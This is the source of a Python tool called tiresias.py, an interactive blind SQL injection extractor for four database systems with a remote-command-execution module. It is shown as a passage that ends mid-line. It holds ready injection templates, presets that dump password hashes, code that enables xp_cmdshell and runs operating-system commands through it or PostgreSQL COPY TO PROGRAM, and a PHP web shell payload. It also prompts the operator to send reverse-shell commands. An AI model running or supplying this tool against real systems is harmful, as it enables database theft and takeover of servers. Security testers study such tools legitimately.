#!/usr/bin/env python3
"""
tiresias.py  -  Interactive blind SQL injection data extractor (MySQL / PostgreSQL / MS-SQL / Oracle)
                + an RCE/escalation module (priv-check then exec) once blind works

Named for Tiresias, the blind seer of Thebes: sightless, yet he divined what was
hidden one answer at a time. So does this tool - it cannot see the response, but
it questions a boolean/time oracle and reconstructs the truth character by character.

A small, self-contained extractor for authorized security testing (systems you own or
have explicit written permission to test). It drives a boolean/time/error-free blind
oracle one yes/no question at a time and reconstructs string data via binary
search on each character.

Design:
  * You describe the HTTP request ONCE, placing the marker  {PAYLOAD}  wherever
    the injection goes (URL, a POST body field, a header value, a cookie...).
  * You give an INJECTION TEMPLATE containing  {COND}  (a SQL boolean) and,
    for time oracles,  {SLEEP}. The tool fills {COND} with questions like
    ASCII(SUBSTR((<your expr>),<pos>,1)) > <guess>  and reads the oracle.
  * You pick the DBMS (mysql/postgresql) and the ORACLE (how a TRUE answer
    looks: a slow response, a marker string present/absent, a status code,
    or a response-length change).

Only standard library + 'requests'.   python3 tiresias.py
"""

import os
import re
import sys
import html
import time
import urllib.parse

try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    sys.exit("[!] This tool needs 'requests':  pip install requests   (or: sudo apt install python3-requests)")

MARK = "{PAYLOAD}"

# ---------------------------------------------------------------------------
# colors (auto-off when not a TTY, or when NO_COLOR is set)
# ---------------------------------------------------------------------------
_COLOR = sys.stdout.isatty() and os.environ.get("NO_COLOR") is None

def _e(code):
    return code if _COLOR else ""

RESET  = _e("\033[0m");  BOLD = _e("\033[1m");   DIM    = _e("\033[2m")
RED    = _e("\033[91m"); GREEN = _e("\033[92m"); YELLOW = _e("\033[93m")
BLUE   = _e("\033[94m"); MAG   = _e("\033[95m"); CYAN   = _e("\033[96m")

def info(m):  print(f"{CYAN}[*]{RESET} {m}")
def good(m):  print(f"{GREEN}[+]{RESET} {m}")
def win(m):   print(f"{GREEN}{BOLD}[\u2713] {m}{RESET}")
def warn(m):  print(f"{YELLOW}[!]{RESET} {m}")
def bad(m):   print(f"{RED}[!]{RESET} {m}")

BANNER = f"""
{CYAN}{BOLD} \u2591\u2580\u2588\u2580\u2591\u2580\u2588\u2580\u2591\u2588\u2580\u2584\u2591\u2588\u2580\u2580\u2591\u2588\u2580\u2580\u2591\u2580\u2588\u2580\u2591\u2588\u2580\u2588\u2591\u2588\u2580\u2580{RESET}
{BLUE}{BOLD} \u2591\u2591\u2588\u2591\u2591\u2591\u2588\u2591\u2591\u2588\u2580\u2584\u2591\u2588\u2580\u2580\u2591\u2580\u2580\u2588\u2591\u2591\u2588\u2591\u2591\u2588\u2580\u2588\u2591\u2580\u2580\u2588{RESET}
{MAG}{BOLD} \u2591\u2591\u2580\u2591\u2591\u2580\u2580\u2580\u2591\u2580\u2591\u2580\u2591\u2580\u2580\u2580\u2591\u2580\u2580\u2580\u2591\u2580\u2580\u2580\u2591\u2580\u2591\u2580\u2591\u2580\u2580\u2580{RESET}
{DIM} \u2550\u2550\u2550\u2550\u2550\u2550{RESET} {YELLOW}blind SQLi oracle{RESET} {DIM}\u2550\u2550\u2550\u2550\u2550\u2550{RESET}
{CYAN}   the shade Odysseus sought in the dark of Hades \u2014{RESET}
{BOLD}   sightless, yet his wits held and his tongue spoke true.{RESET}
{GREEN}   divining the hidden, one yes/no at a time{RESET}
{DIM}   mysql {MAG}\u2022{RESET}{DIM} postgres {MAG}\u2022{RESET}{DIM} mssql {MAG}\u2022{RESET}{DIM} oracle {MAG}\u2022{RESET}{DIM} +RCE{RESET}"""

# ---------------------------------------------------------------------------
# DBMS-specific SQL fragments. {expr} is a scalar subquery (e.g. SELECT ...).
# ---------------------------------------------------------------------------
DBMS = {
    "postgresql": {
        "length": "LENGTH(({expr})::text)",
        "ascii":  "ASCII(SUBSTR(({expr})::text,{pos},1))",
        # Suggested injection templates (you can edit / replace in the wizard):
        "time_tpl": "1'||(CASE WHEN ({COND}) THEN pg_sleep({SLEEP}) ELSE pg_sleep(0) END)::text||'",
        "bool_tpl": "1' AND ({COND})-- -",
        "presets": {
            "current user":       "SELECT current_user",
            "version":            "SELECT version()",
            "is superuser":       "SELECT usesuper::text FROM pg_user WHERE usename=current_user",
            "databases":          "SELECT string_agg(datname,',') FROM pg_database",
            "tables (public)":    "SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='public'",
            "columns of table T": "SELECT string_agg(column_name,',') FROM information_schema.columns WHERE table_name='T'",
            "password hashes":    "SELECT string_agg(usename||':'||passwd,',') FROM pg_shadow",
        },
        # RCE: COPY ... TO PROGRAM runs an OS command (superuser only, needs
        # STACKED-query support at the injection point - PG blocks it inline).
        "rce": {
            "kind": "stacked",
            "primitive": "COPY (SELECT 1) TO PROGRAM",
            "priv_checks": [
                ("superuser", "SELECT usesuper::int::text FROM pg_user WHERE usename=current_user"),
                ("version",   "SELECT version()"),
            ],
            "cap_label": "superuser",
            "cap_ok":    lambda f: f.get("superuser", "").strip() == "1",
            "exec_tpl":   "x'; {STMT}-- ",
            "enable_stmt": None,
            "run_stmt":    "COPY (SELECT 1) TO PROGRAM '{CMD}'",
            "delay_stmt":  "SELECT pg_sleep({N})",
            "delay_cmd":   "COPY (SELECT 1) TO PROGRAM 'sleep {N}'",
        },
    },
    "mysql": {
        "length": "LENGTH(({expr}))",
        "ascii":  "ASCII(SUBSTRING(({expr}),{pos},1))",
        "time_tpl": "1' AND IF(({COND}),SLEEP({SLEEP}),0)-- -",
        "bool_tpl": "1' AND ({COND})-- -",
        "presets": {
            "current user":       "SELECT current_user()",
            "version":            "SELECT version()",
            "current database":   "SELECT database()",
            "databases":          "SELECT GROUP_CONCAT(schema_name) FROM information_schema.schemata",
            "tables (current db)":"SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()",
            "columns of table T": "SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='T'",
            "mysql users":        "SELECT GROUP_CONCAT(user,0x3a,authentication_string) FROM mysql.user",
        },
        # RCE: INTO OUTFILE writes a file (needs FILE priv + a secure_file_priv
        # that allows the path). It CANNOT go through a boolean/time oracle - it
        # must ride a UNION SELECT - so the tool checks privs then GENERATES the
        # payload for you to fire at a UNION-based injection point.
        "rce": {
            "kind": "outfile",
            "primitive": "INTO OUTFILE",
            "priv_checks": [
                ("secure_file_priv", "SELECT @@secure_file_priv"),
                ("FILE priv (any grantee)",
                 "SELECT IF(SUM(privilege_type='FILE')>0,'YES','NO') FROM information_schema.user_privileges"),
            ],
            "webshell": "<?php system($_REQUEST['cmd']); ?>",
        },
    },
    "mssql": {
        "length": "LEN(CAST(({expr}) AS varchar(8000)))",
        "ascii":  "ASCII(SUBSTRING(CAST(({expr}) AS varchar(8000)),{pos},1))",
        # Time-based on MSSQL needs a statement (WAITFOR), so the default template
        # uses a STACKED query (;). Needs stacked-query support at the injection
        # point (common with .NET SqlClient). If stacking is blocked, use a
        # boolean oracle with bool_tpl instead, or extract error-based by hand.
        "time_tpl": "x'; IF ({COND}) WAITFOR DELAY '0:0:{SLEEP}'-- ",
        "bool_tpl": "x' AND ({COND})-- ",
        "presets": {
            "current login":      "SELECT SYSTEM_USER",
            "current user":       "SELECT USER_NAME()",
            "version":            "SELECT @@version",
            "current database":   "SELECT DB_NAME()",
            "is sysadmin":        "SELECT IS_SRVROLEMEMBER('sysadmin')",
            "databases":          "SELECT STRING_AGG(name,',') FROM sys.databases",
            "tables (current db)":"SELECT STRING_AGG(name,',') FROM sys.tables",
            "columns of table T": "SELECT STRING_AGG(name,',') FROM sys.columns WHERE object_id=OBJECT_ID('T')",
        },
        # RCE: xp_cmdshell runs an OS command (sysadmin; enable via sp_configure
        # if off). Needs STACKED-query support (;) - the default .NET SqlClient
        # allows it, which is what the time template already relies on.
        "rce": {
            "kind": "stacked",
            "primitive": "xp_cmdshell",
            "priv_checks": [
                ("sysadmin", "SELECT IS_SRVROLEMEMBER('sysadmin')"),
                ("xp_cmdshell",
                 "SELECT CAST(ISNULL((SELECT value_in_use FROM sys.configurations WHERE name='xp_cmdshell'),0) AS varchar(4))"),
            ],
            "cap_label": "sysadmin",
            "cap_ok":    lambda f: f.get("sysadmin", "").strip() == "1",
            "exec_tpl":   "x'; {STMT}-- ",
            "enable_stmt": "EXEC sp_configure 'show advanced options',1;RECONFIGURE;"
                           "EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;",
            "run_stmt":    "EXEC xp_cmdshell '{CMD}'",
            "delay_stmt":  "WAITFOR DELAY '0:0:{N}'",
            "delay_cmd":   "EXEC xp_cmdshell 'ping -n {N1} 127.0.0.1'",
        },
    },
    "oracle": {
        # Oracle wants everything cast to a character type and read FROM dual.
        "length": "LENGTH(CAST(({expr}) AS VARCHAR2(4000)))",
        "ascii":  "ASCII(SUBSTR(CAST(({expr}) AS VARCHAR2(4000)),{pos},1))",
        # Time-based: Oracle has no SLEEP(). DBMS_PIPE.RECEIVE_MESSAGE blocks for
        # {SLEEP}s waiting for a message that never comes - low-priv and reliable.
        "time_tpl": "1' AND 1=(CASE WHEN ({COND}) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',{SLEEP}) ELSE 0 END)-- -",
        "bool_tpl": "1' AND ({COND})-- -",
        "presets": {
            "current user":       "SELECT user FROM dual",
            "version":            "SELECT banner FROM v$version WHERE ROWNUM=1",
            "current schema":     "SELECT SYS_CONTEXT('USERENV','CURRENT_SCHEMA') FROM dual",
            "is DBA":             "SELECT CASE WHEN COUNT(*)>0 THEN 'YES' ELSE 'NO' END FROM user_role_privs WHERE granted_role='DBA'",
            "users/schemas":      "SELECT LISTAGG(username,',') WITHIN GROUP (ORDER BY username) FROM all_users",
            "tables (my schema)": "SELECT LISTAGG(table_name,',') WITHIN GROUP (ORDER BY table_name) FROM user_tables",
            "columns of table T": "SELECT LISTAGG(column_name,',') WITHIN GROUP (ORDER BY column_name) FROM all_tab_columns WHERE table_name='T'",
            "password hashes":    "SELECT LISTAGG(name||':'||spare4,',') WITHIN GROUP (ORDER BY name) FROM sys.user$ WHERE spare4 IS NOT NULL",
        },
        # RCE: Oracle has no clean blind/stacked OS-exec primitive. The real paths
        # (DBMS_SCHEDULER jobs, Java stored procs) need a PL/SQL block, not a
        # boolean/time oracle - so the tool checks privs then GENERATES a payload
        # for you to fire where PL/SQL runs (a stacked point or injectable proc).
        "rce": {
            "kind": "advisory",
            "primitive": "DBMS_SCHEDULER / Java",
            "priv_checks": [
                ("DBA", "SELECT CASE WHEN COUNT(*)>0 THEN 'YES' ELSE 'NO' END FROM user_role_privs WHERE granted_role='DBA'"),
                ("CREATE JOB priv",
                 "SELECT CASE WHEN COUNT(*)>0 THEN 'YES' ELSE 'NO' END FROM user_sys_privs WHERE privilege IN ('CREATE JOB','CREATE ANY JOB')"),
                ("version", "SELECT banner FROM v$version WHERE ROWNUM=1"),
            ],
            "cap_label": "DBA",
            "cap_ok":    lambda f: f.get("DBA", "").strip().upper() == "YES",
        },
    },
}

RCE_VERIFY_SECS = 5  # delay used to blind-verify a stacked statement fired


# ---------------------------------------------------------------------------
# small input helpers
# ---------------------------------------------------------------------------
def ask_str(prompt, default=None):
    d = f" [{default}]" if default is not None else ""
    v = input(f"{prompt}{d}: ").strip()
    return v if v else (default if default is not None else "")

def ask_choice(prompt, choices):
    choices = list(choices)
    for i, c in enumerate(choices, 1):
        print(f"   {i}) {c}")
    while True:
        v = input(f"{prompt} [1-{len(choices)}]: ").strip()
        if v.isdigit() and 1 <= int(v) <= len(choices):
            return choices[int(v) - 1]

def ask_yn(prompt, default=True):
    d = "Y/n" if default else "y/N"
    v = input(f"{prompt} [{d}]: ").strip().lower()
    if not v:
        return default
    return v.startswith("y")


# ---------------------------------------------------------------------------
# request sending + oracle
# ---------------------------------------------------------------------------
def send(cfg, payload):
    """Insert payload at the {PAYLOAD} marker and fire the request."""
    p = urllib.parse.quote(payload, safe="") if cfg["urlencode"] else payload
    url = cfg["url"].replace(MARK, p)
    headers = {k: v.replace(MARK, p) for k, v in cfg["headers"].items()}
    body = cfg["body"].replace(MARK, p) if cfg["body"] is not None else None
    t0 = time.time()
    r = cfg["session"].request(
        cfg["method"], url, headers=headers, data=body,
        timeout=cfg["timeout"], proxies=cfg["proxies"],
        verify=False, allow_redirects=False,
    )
    return r, time.time() - t0

def oracle_true(cfg, r, elapsed):
    o = cfg["oracle"]
    if o["type"] == "time":
        return elapsed >= o["threshold"]
    if o["type"] == "content":
        present = o["marker"] in r.text
        return present if o["true_if_present"] else (not present)
    if o["type"] == "status":
        return r.status_code == o["code"]
    if o["type"] == "length":
        return len(r.content) > o["threshold"]
    return False

def ask_cond(cfg, cond):
    """Ask the database one yes/no question (a SQL boolean) -> True/False."""
    payload = cfg["template"].replace("{COND}", cond)
    if "{SLEEP}" in payload:
        s = cfg["sleep"]
        s = int(s) if float(s).is_integer() else s  # '0:0:5' not '0:0:5.0' for MSSQL WAITFOR
        payload = payload.replace("{SLEEP}", str(s))
    for attempt in range(cfg["retries"] + 1):
        try:
            r, el = send(cfg, payload)
            if cfg["delay"]:
                time.sleep(cfg["delay"])
            cfg["_last_elapsed"] = el
            result = oracle_true(cfg, r, el)
            if cfg.get("_debug"):
                tag = f"{GREEN}T{RESET}" if result else f"{RED}F{RESET}"
                print(f"   {DIM}[dbg]{RESET} {el:5.2f}s {len(r.content)}B "
                      f"{tag} {DIM}| {payload[:80]}{RESET}")
            return result
        except requests.RequestException as e:
            if attempt >= cfg["retries"]:
                print(f"\n[!] request failed: {e}")
                raise
            time.sleep(1)


# ---------------------------------------------------------------------------
# binary-search extraction
# ---------------------------------------------------------------------------
def bisect(pred, lo, hi):
    """Return value v in [lo,hi]; pred(n) is True iff value > n."""
    while lo < hi:
        mid = (lo + hi) // 2
        if pred(mid):
            lo = mid + 1
        else:
            hi = mid
    return lo

def fmt_time(s):
    """Seconds -> H:MM:SS (or M:SS under an hour)."""
    s = int(round(s))
    h, rem = divmod(s, 3600)
    m, sec = divmod(rem, 60)
    return f"{h}:{m:02d}:{sec:02d}" if h else f"{m:02d}:{sec:02d}"

def extract(cfg, expr, maxlen=None):
    if cfg.get("mode") == "reflected":
        return extract_reflected(cfg, expr)
    d = DBMS[cfg["dbms"]]
    lenf = d["length"].format(expr=expr)
    info("finding length ...")
    L = bisect(lambda n: ask_cond(cfg, f"{lenf}>{n}"), 0, maxlen or 256)
    if L == 0:
        warn("length is 0 (NULL result, no rows, or bad expression/context).")
        return ""
    avg = (cfg.get("_t_true", 0) + cfg.get("_t_false", 0)) / 2 or None
    est_reqs = 8 * L
    if avg:
        est = est_reqs * avg
        good(f"length = {BOLD}{L}{RESET}.  ~{est_reqs} requests, "
             f"est. {BOLD}{YELLOW}{fmt_time(est)}{RESET} at {avg:.2f}s/req.")
    else:
        good(f"length = {BOLD}{L}{RESET}.  ~{est_reqs} requests.")
    out = []
    t_start = time.time()
    for pos in range(1, L + 1):
        ascf = d["ascii"].format(expr=expr, pos=pos)
        code = bisect(lambda n: ask_cond(cfg, f"{ascf}>{n}"), 0, 255)
        out.append(chr(code))
        shown = "".join(c if c.isprintable() else f"\\x{ord(c):02x}" for c in out)
        rate = (time.time() - t_start) / pos
        eta = rate * (L - pos)
        bar = f"{CYAN}char {pos:>3}/{L}{RESET} {DIM}ETA {fmt_time(eta)}{RESET}"
        print(f"{GREEN}[+]{RESET} {bar}  : {BOLD}{GREEN}{shown}{RESET}")
    win(f"done in {fmt_time(time.time() - t_start)}")
    return "".join(out)


# ---------------------------------------------------------------------------
# reflected / UNION extraction (output echoed back -> read it directly, one
# request per value, no binary search). Only works where the app reflects query
# output; a pure boolean/time-blind point still needs extract() above.
# ---------------------------------------------------------------------------
def _reflect_expr(dbms, expr, S):
    """Wrap a scalar SQL expr so its value is bracketed by sentinel S in the output.
    Quoted literals are fine here: inside a UNION SELECT we are writing fresh SQL,
    not sitting inside the original string, so the '...' don't collide."""
    if dbms == "postgresql":
        return f"('{S}'||({expr})::text||'{S}')"
    if dbms == "mssql":
        return f"('{S}'+CAST(({expr}) AS varchar(8000))+'{S}')"
    if dbms == "oracle":
        return f"('{S}'||CAST(({expr}) AS VARCHAR2(4000))||'{S}')"
    return f"CONCAT('{S}',({expr}),'{S}')"          # mysql (default)

def _union_payload(cfg, inner_expr):
    """Build  ' UNION SELECT NULL,..,<inner>,..,NULL-- -  (inner in the reflected column)."""
    refl = cfg["refl"]
    cols = ["NULL"] * refl["ncols"]
    cols[refl["pos"] - 1] = inner_expr
    return f"' UNION SELECT {','.join(cols)}-- -"

def extract_reflected(cfg, expr):
    """Pull expr's value in ONE request by reading between the sentinels."""
    refl = cfg.get("refl")
    if not refl:
        warn("reflected mode isn't configured - type 'r' to run reflected setup.")
        return ""
    S = refl["sent"]
    payload = _union_payload(cfg, _reflect_expr(cfg["dbms"], expr, S))
    try:
        r, _ = send(cfg, payload)
    except requests.RequestException as e:
        bad(f"request failed ({e})");  return ""
    if cfg.get("_debug"):
        print(f"   {DIM}[dbg] {len(r.content)}B | {payload[:90]}{RESET}")
    m = re.search(re.escape(S) + r"(.*?)" + re.escape(S), r.text, re.S)
    if not m:
        warn("sentinel not echoed back - expr may return >1 row (wrap in "
             "GROUP_CONCAT/string_agg), wrong column, or a non-UNION context.")
        return ""
    return html.unescape(m.group(1))

def _detect_reflect_col(cfg, ncols, probe="RfLxCoL7"):
    """Find which UNION column is echoed: put a token in each position, see which shows."""
    for pos in range(1, ncols + 1):
        cols = ["NULL"] * ncols
        cols[pos - 1] = f"'{probe}'"
        try:
            r, _ = send(cfg, f"' UNION SELECT {','.join(cols)}-- -")
        except requests.RequestException:
            continue
        if probe in r.text:
            return pos
    return None

def setup_reflected(cfg):
    """Configure + verify reflected extraction (column count, reflected column, sentinel)."""
    info("Reflected mode: output is read straight from the response (1 request/value).")
    # column count
    det = None
    try:
        info("detecting UNION column count (ORDER BY probe) ... (Ctrl-C to skip)")
        det = _detect_union_cols(cfg)
    except KeyboardInterrupt:
        pass
    if det:
        good(f"detected {BOLD}{det}{RESET} columns.")
    else:
        warn("couldn't auto-detect columns. Usually the injection isn't landing as SQL here:")
        print(f"   {DIM}- wrong request setup (URL-encode, body field, or {MARK} marker placement)\n"
              f"   - this point isn't UNION-injectable (try a blind oracle instead)\n"
              f"   - target momentarily down. You can still enter the count by hand to try.{RESET}")
    n = ask_str("number of UNION columns (blank to abort reflected setup)", str(det) if det else "")
    if not n.isdigit():
        warn("reflected setup aborted (no column count). Extraction won't run until you "
             "type 'r' to retry, or restart and pick a blind oracle.")
        cfg["refl"] = None
        return False
    ncols = int(n)
    # reflected column
    info("detecting which column is echoed back ...")
    dp = _detect_reflect_col(cfg, ncols)
    if dp:
        good(f"column {BOLD}{dp}{RESET} is reflected.")
    else:
        warn("no column echoed a test token (types may be incompatible) - set it manually.")
    p = ask_str("1-based column that is reflected", str(dp) if dp else "1")
    pos = int(p) if p.isdigit() and 1 <= int(p) <= ncols else 1
    # sentinel
    S = ask_str("sentinel token to bracket the data (alnum, no collisions)", "zZ7tRsX")
    cfg["refl"] = {"ncols": ncols, "pos": pos, "sent": S}
    # verify round-trip
    info("verifying with a known literal ...")
    got = extract_reflected(cfg, "'trs_ok'")
    if got == "trs_ok":
        win(f"reflected extraction works ({ncols} cols, col {pos}, sentinel {S!r}).\n")
        return True
    warn(f"round-trip returned {got!r}, expected 'trs_ok'. Check column/sentinel; "
         f"you can still try extracting.\n")
    return False


# ---------------------------------------------------------------------------
# wizard
# ---------------------------------------------------------------------------
def wizard():
    print(BANNER)
    print(f"{DIM}  Authorized testing only. Put {{PAYLOAD}} where the injection goes.{RESET}\n")

    cfg = {"session": requests.Session(), "headers": {}, "body": None}

    # --- request ---
    cfg["method"] = ask_choice("HTTP method", ["GET", "POST"])
    print("\nEnter the URL. For GET injection include the marker, e.g.")
    print("   http://t/view.php?id={PAYLOAD}")
    cfg["url"] = ask_str("URL")

    print("\nExtra headers (blank line to finish). Format 'Name: value'.")
    print("A header value may contain {PAYLOAD} (e.g. a Cookie or X-Forwarded-For).")
    while True:
        h = input("   header> ").strip()
        if not h:
            break
        if ":" in h:
            k, v = h.split(":", 1)
            cfg["headers"][k.strip()] = v.strip()
        else:
            print("   (need 'Name: value')")

    if cfg["method"] == "POST":
        print("\nPOST body. Put {PAYLOAD} in the injectable field, e.g.")
        print("   name=a&email=a@a&height={PAYLOAD}&age=1")
        cfg["body"] = ask_str("body")
        cfg["headers"].setdefault("Content-Type",
                                  "application/x-www-form-urlencoded")

    if MARK not in (cfg["url"] + (cfg["body"] or "") + "".join(cfg["headers"].values())):
        print(f"\n[!] Warning: marker {MARK} not found anywhere in the request.")

    cfg["urlencode"] = ask_yn("URL-encode the payload before inserting?", True)

    # --- dbms ---
    print()
    cfg["dbms"] = ask_choice("Back-end DBMS", ["postgresql", "mysql", "mssql", "oracle"])
    d = DBMS[cfg["dbms"]]

    # --- oracle ---
    print("\nHow does a TRUE answer show up? (the oracle)")
    otype = ask_choice("Oracle type",
                       ["time (slow response)",
                        "content (a string appears / disappears)",
                        "status (a specific HTTP status code)",
                        "length (response bigger than a threshold)",
                        "reflected UNION (query output is echoed in the response)"])
    cfg["oracle"] = {}
    cfg["mode"] = "blind"
    if otype.startswith("reflected"):
        # no boolean oracle: data is read straight from the response. The UNION is
        # configured + verified in main() (needs timeout/proxy, set just below).
        cfg["mode"] = "reflected"
        cfg["sleep"] = 0
        cfg["template"] = ""
        cfg["oracle"]["type"] = "reflected"
        print(f"{DIM}  Reflected mode selected - the UNION will be set up after the request options.{RESET}")
    elif otype.startswith("time"):
        cfg["oracle"]["type"] = "time"
        cfg["sleep"] = float(ask_str("sleep seconds for TRUE", "3"))
        thr = ask_str("treat as TRUE when response >= N seconds", str(cfg["sleep"] * 0.8))
        cfg["oracle"]["threshold"] = float(thr)
        cfg["template"] = ask_str("time injection template ({COND},{SLEEP})",
                                  d["time_tpl"])
    elif otype.startswith("content"):
        cfg["oracle"]["type"] = "content"
        cfg["sleep"] = 0
        cfg["oracle"]["marker"] = ask_str("marker string to look for in the response")
        cfg["oracle"]["true_if_present"] = ask_yn("TRUE means marker is PRESENT?", True)
        cfg["template"] = ask_str("boolean injection template ({COND})", d["bool_tpl"])
    elif otype.startswith("status"):
        cfg["oracle"]["type"] = "status"
        cfg["sleep"] = 0
        cfg["oracle"]["code"] = int(ask_str("HTTP status that means TRUE", "200"))
        cfg["template"] = ask_str("boolean injection template ({COND})", d["bool_tpl"])
    else:
        cfg["oracle"]["type"] = "length"
        cfg["sleep"] = 0
        cfg["oracle"]["threshold"] = int(ask_str("TRUE when response length > N bytes"))
        cfg["template"] = ask_str("boolean injection template ({COND})", d["bool_tpl"])

    # --- misc ---
    print()
    cfg["timeout"] = float(ask_str("request timeout seconds", "30"))
    cfg["delay"] = float(ask_str("delay between requests seconds", "0"))
    cfg["retries"] = int(ask_str("retries on network error", "2"))
    cfg["_debug"] = ask_yn("debug mode (print each request's payload + signal)?", False)
    if ask_yn("route through a proxy (e.g. Burp 127.0.0.1:8080)?", False):
        px = ask_str("proxy url", "http://127.0.0.1:8080")
        cfg["proxies"] = {"http": px, "https": px}
    else:
        cfg["proxies"] = None

    return cfg


def calibrate(cfg):
    info("Calibrating oracle: asking a known-TRUE (1=1) and known-FALSE (1=2)...")
    try:
        t = ask_cond(cfg, "1=1")
        cfg["_t_true"] = cfg.get("_last_elapsed", 0)
        f = ask_cond(cfg, "1=2")
        cfg["_t_false"] = cfg.get("_last_elapsed", 0)
    except Exception:
        return False
    tc = f"{GREEN}{t}{RESET}" if t else f"{RED}{t}{RESET}"
    fc = f"{GREEN}{f}{RESET}" if not f else f"{RED}{f}{RESET}"
    print(f"    1=1 -> {tc} ({cfg['_t_true']:.2f}s)    1=2 -> {fc} ({cfg['_t_false']:.2f}s)")
    if t and not f:
        avg = (cfg["_t_true"] + cfg["_t_false"]) / 2
        good(f"Oracle calibrated. {BOLD}~{avg:.2f}s/req{RESET} average "
             f"(TRUE {cfg['_t_true']:.2f}s / FALSE {cfg['_t_false']:.2f}s).")
        print(f"    {DIM}Rule of thumb: ~8 requests/char \u2248 {fmt_time(8 * avg)} per char.{RESET}\n")
        return True
    bad(f"Calibration {BOLD}FAILED{RESET}{RED} - template/quoting/oracle is off.{RESET}")
    print(f"    {DIM}Fix that before extracting (garbage in = garbage out).{RESET}\n")
    return False


# ---------------------------------------------------------------------------
# RCE / escalation module
#   - priv checks reuse the blind extractor (any oracle)
#   - stacked primitives (mssql xp_cmdshell, pg COPY TO PROGRAM) are fired and
#     verified blind via a timed command
#   - mysql INTO OUTFILE is generated for a UNION injection point (can't blind)
# ---------------------------------------------------------------------------
def _exec_payload(cfg, stmt):
    tpl = cfg.get("_exec_tpl") or DBMS[cfg["dbms"]]["rce"]["exec_tpl"]
    return tpl.replace("{STMT}", stmt)

def _fire(cfg, stmt):
    """Fire a side-effect statement once; return (response, elapsed)."""
    payload = _exec_payload(cfg, stmt)
    if cfg.get("_debug"):
        print(f"   {DIM}[dbg] fire | {payload[:120]}{RESET}")
    for attempt in range(cfg["retries"] + 1):
        try:
            return send(cfg, payload)
        except requests.RequestException:
            if attempt >= cfg["retries"]:
                raise
            time.sleep(1)

def _verify_delay(cfg, stmt, n):
    """Fire a statement expected to take ~n s; True if the response hung."""
    info(f"time-verify (expect ~{n}s hang) ...")
    try:
        _, el = _fire(cfg, stmt)
    except requests.RequestException as e:
        bad(f"request failed: {e}");  return False
    ok = el >= n * 0.6
    (good if ok else warn)(f"elapsed {el:.2f}s -> {'DELAY seen' if ok else 'no delay'}")
    return ok

def check_privs(cfg):
    d = DBMS[cfg["dbms"]]
    info(f"Checking privileges relevant to RCE on {BOLD}{cfg['dbms']}{RESET} ...")
    if cfg.get("oracle", {}).get("type") == "time":
        print(f"   {DIM}(slow time oracle - Ctrl-C skips the current field, e.g. a long "
              f"version string you don't need for RCE){RESET}")
    findings = {}
    for label, expr in d["rce"]["priv_checks"]:
        print(f"  {DIM}- {label}{RESET}")
        try:
            val = extract(cfg, expr, maxlen=64)
        except KeyboardInterrupt:
            warn(f"{label}: skipped (Ctrl-C).");  findings[label] = "";  print();  continue
        except Exception as e:
            bad(f"{label}: extraction failed ({e})");  val = ""
        findings[label] = val
        good(f"{label} = {BOLD}{val!r}{RESET}")
    return findings

def _rce_stacked(cfg, findings):
    """mssql / postgresql: fire a stacked command primitive, verify by timing."""
    dbms = cfg["dbms"];  rce = DBMS[dbms]["rce"]
    if not rce["cap_ok"](findings):
        bad(f"Not {rce['cap_label']} -> {rce['primitive']} is not available this way.")
        print(f"   {DIM}(Other escalation paths may still exist - check manually.){RESET}")
        return
    good(f"{rce['cap_label']}: yes -> {BOLD}{rce['primitive']}{RESET} RCE is available.")
    print(f"   {DIM}Requires stacked-query support at the injection point.{RESET}")
    cfg["_exec_tpl"] = ask_str("exec template ({STMT}) - match the breakout your extraction used",
                               rce["exec_tpl"])
    n = RCE_VERIFY_SECS
    if not _verify_delay(cfg, rce["delay_stmt"].format(N=n), n):
        warn(f"A stacked no-op did NOT delay -> this point may not allow stacking, "
             f"so {rce['primitive']} will likely fail here.")
        if not ask_yn("continue anyway?", False):
            return

    # mssql only: enable xp_cmdshell if it is off
    if rce.get("enable_stmt") and findings.get("xp_cmdshell", "").strip() != "1":
        warn("xp_cmdshell is currently DISABLED.")
        if ask_yn("enable it via sp_configure now?", True):
            _fire(cfg, rce["enable_stmt"])
            try:
                v = extract(cfg, DBMS["mssql"]["rce"]["priv_checks"][1][1], maxlen=4)
                good(f"xp_cmdshell now = {v!r}")
            except Exception:
                pass

    print(f"\n{DIM}Blind context: command OUTPUT is not returned. Fire a command that calls\n"
          f"  back to you (reverse shell) or has an observable side effect.{RESET}")
    warn(f"Avoid single quotes inside the command (they collide with the "
         f"'{rce['primitive']}' string literal) - prefer a base64/encoded one-liner.")
    while True:
        cmd = ask_str("command to run (blank to finish)")
        if not cmd:
            break
        if ask_yn("prove execution first with a timed test command?", False):
            dc = rce["delay_cmd"].format(N=RCE_VERIFY_SECS, N1=RCE_VERIFY_SECS + 1)
            _verify_delay(cfg, dc, RCE_VERIFY_SECS)
        if not ask_yn(f"{RED}{BOLD}EXECUTE{RESET} {rce['primitive']} '{cmd}' on the target now?", False):
            continue
        _fire(cfg, rce["run_stmt"].format(CMD=cmd))
        good("fired. No output in a blind context - watch your listener / the side effect.")

def _detect_union_cols(cfg, maxcols=25):
    """Blindly find the UNION column count with `ORDER BY N`: responses are stable
    while N <= the real count, then change (error echoed / page differs) once N
    exceeds it. Keys on response-length change, not status (apps often swallow the
    SQL error into a 200). Uses the same '...-- - breakout as the UNION payload.
    Returns the count, or None if inconclusive (caller falls back to asking)."""
    def probe(n):
        r, _ = send(cfg, f"' ORDER BY {n}-- -")
        return len(r.content), r.status_code
    try:
        base_len, base_st = probe(1)
        jitter_len, _ = probe(1)            # second read to gauge dynamic jitter
    except requests.RequestException as e:
        warn(f"column probe failed ({e}).")
        return None
    tol = max(abs(base_len - jitter_len) * 2, 8)
    last_ok = 1
    for n in range(2, maxcols + 1):
        try:
            ln, st = probe(n)
        except requests.RequestException:
            break
        if st != base_st or abs(ln - base_len) > tol:
            return last_ok                   # n is the first that errored -> count = n-1
        last_ok = n
    return None                              # no boundary within maxcols -> inconclusive

def _rce_outfile(cfg, findings):
    """mysql: generate an INTO OUTFILE UNION payload (cannot ride a blind oracle)."""
    rce = DBMS["mysql"]["rce"]
    sfp = findings.get("secure_file_priv", "")
    filp = findings.get("FILE priv (any grantee)", "").strip().upper()
    print()
    if sfp == "":
        warn("secure_file_priv came back EMPTY/0-length. Empty string = write ANYWHERE; "
